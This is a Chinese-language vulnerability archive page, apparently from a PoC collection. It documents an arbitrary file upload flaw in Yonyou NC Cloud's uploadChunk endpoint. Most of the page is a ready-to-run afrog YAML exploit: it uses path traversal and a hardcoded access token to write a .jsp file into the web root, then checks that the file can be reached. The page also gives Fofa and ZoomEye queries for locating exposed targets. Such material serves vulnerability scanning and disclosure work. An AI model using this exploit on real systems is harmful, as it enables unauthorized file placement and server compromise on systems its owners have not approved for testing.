---
title: 'yonyou-nccloud-uploadchunk-fileupload: ​用友NC Cloud uploadChunk 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-uploadchunk-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/k7Z1JGlZf2pMTqYOI6dTKeVjfVkamIEMqroOgkB2vJc8yzZpkigDw9rMM2y7s5_WH_HctgB5XXpRmd3qe21fnKxWehXCdVDreqPe6Eu6buB_eNjbpk5kT8xTojxbzjk1ge4p4MNwwWWrq-I
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-Cloud%20uploadChunk%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://www.cnblogs.com/spmonkey/p/18013613
- https://cn-sec.com/archives/2220744.html
- https://cn-sec.com/archives/2307250.html
- https://cn-sec.com/archives/2489529.html
- https://github.com/MD-SEC/MDPOCS
- https://blog.csdn.net/jjjj1029056414/article/details/134913441
---

# yonyou-nccloud-uploadchunk-fileupload: ​用友NC Cloud uploadChunk 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k7Z1JGlZf2pMTqYOI6dTKeVjfVkamIEMqroOgkB2vJc8yzZpkigDw9rMM2y7s5_WH_HctgB5XXpRmd3qe21fnKxWehXCdVDreqPe6Eu6buB_eNjbpk5kT8xTojxbzjk1ge4p4MNwwWWrq-I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="用友-NC-Cloud"ZoomEye: app:"Yonyou NC Cloud"

## PoC

```yaml
id: yonyou-nccloud-uploadchunk-fileupload

info:
  name: ​用友NC Cloud uploadChunk 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Fofa: app="用友-NC-Cloud"
    ZoomEye: app:"Yonyou NC Cloud"
  reference:
    - https://mp.weixin.qq.com/s/fhyZhmqjJST7KEi1oiGm0g
  tags: yonyou,nccloud,fileupload
  created: 2023/12/07

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /ncchr/pm/fb/attachment/uploadChunk?fileGuid=/../../../nccloud/&chunk=1&chunks=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
        accessTokenNcc: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyaWQiOiIxIn0.F5qVK-ZZEgu3WjlzIANk2JXwF49K5cBruYMnIOxItOQ
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.jsp\"\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /nccloud/{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-nccloud-uploadchunk-fileupload-用友nc-cloud-uploadchunk-任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-nccloud-uploadchunk-fileupload-用友nc-cloud-uploadchunk-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-uploadchunk-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-Cloud%20uploadChunk%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://www.cnblogs.com/spmonkey/p/18013613
- https://cn-sec.com/archives/2220744.html
- https://cn-sec.com/archives/2307250.html
- https://cn-sec.com/archives/2489529.html
- https://github.com/MD-SEC/MDPOCS
- https://blog.csdn.net/jjjj1029056414/article/details/134913441
